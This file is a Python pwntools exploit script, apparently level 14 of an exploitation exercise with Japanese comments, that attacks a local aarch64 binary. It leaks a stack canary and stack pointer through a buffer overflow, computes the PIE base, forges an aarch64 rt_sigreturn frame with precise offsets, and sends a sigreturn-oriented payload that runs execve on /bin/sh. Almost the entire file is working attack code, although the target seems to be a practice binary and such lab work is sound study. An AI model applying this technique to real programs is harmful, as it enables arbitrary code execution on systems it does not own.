"""SROP。rt_sigreturn で全レジスタを復元して execve（Lv14）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def sigframe_aarch64(pc: int, sp: int, regs: dict) -> bytes:
    """aarch64 の rt_sigframe を組む（カーネルが実際に積むフレームをダンプして確定した配置）。

      frame+304  sigcontext.fault_address
      frame+312  regs[0..30]（x0 が 312、x30 が 552）
      frame+560  sp
      frame+568  pc
      frame+576  pstate
      frame+584  __reserved[4096]（先頭に fpsimd_context が要る）

    ここが今回いちばん詰まったところ。ucontext の大きさを 168 と勘違いすると全体が 8 バイトずれ、
    pc は合っているのに実行すると SEGV_ACCERR になる。さらに予約域の fpsimd_context
    （magic 0x46508001, size 528）が無いと、カーネルは不正なフレームとして落とす。
    """
    f = bytearray(584 + 4096)
    for r, v in regs.items():
        f[312 + 8 * r: 312 + 8 * r + 8] = p64(v)
    f[560:568] = p64(sp)
    f[568:576] = p64(pc)
    f[576:584] = p64(0)                     # pstate
    f[592:596] = p32(0x46508001)            # fpsimd_context.magic
    f[596:600] = p32(528)                   # fpsimd_context.size
    return bytes(f)

def run_level14() -> bool:
    """SROP。x8 = 139 で rt_sigreturn を呼び、フレームから x0/x1/x2/x8/pc を復元して execve。"""
    elf = ELF("./hello_aarch64_big", checksec=False)
    sigret = elf.symbols["gadget_sigreturn"]

    for attempt in range(1, 21):
        io = process("./hello_aarch64_big", stdout=PIPE)
        stack = [l for l in open(f"/proc/{io.pid}/maps") if "[stack]" in l][0].split()[0]
        lo, hi = (int(x, 16) for x in stack.split("-"))

        io.send(b"A" * 256 + b"\x41")
        leak = recv_leak(io)[257:]
        if len(leak) < 13:
            io.close()
            continue
        canary = b"\x00" + leak[:7]
        x29 = int.from_bytes(leak[7:13], "little")       # buf+280（有効なスタック）
        if not (lo <= x29 < hi):
            io.close()
            continue

        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)
        l2 = recv_leak(io)[272:]
        if len(l2) < 6:
            io.close()
            continue
        pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
        if pie & 0xFFF or pie == 0:
            io.close()
            continue

        frame = sigframe_aarch64(
            pc=pie + elf.symbols["gadget_syscall"],
            sp=x29,
            regs={0: pie + elf.symbols["binsh"],
                  1: pie + elf.symbols["argv_lv14"],
                  2: 0,
                  8: 221},
        )
        payload = b"A" * 256 + canary + b"B" * 8 + p64(pie + sigret) + frame
        log.success(f"pie={pie:#x} sp={x29:#x} frame={len(frame)} バイト (attempt {attempt})")
        io.send(payload)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-150:])
        return stage_marker(14) in out
    return False


def run() -> bool:
    return run_level14()
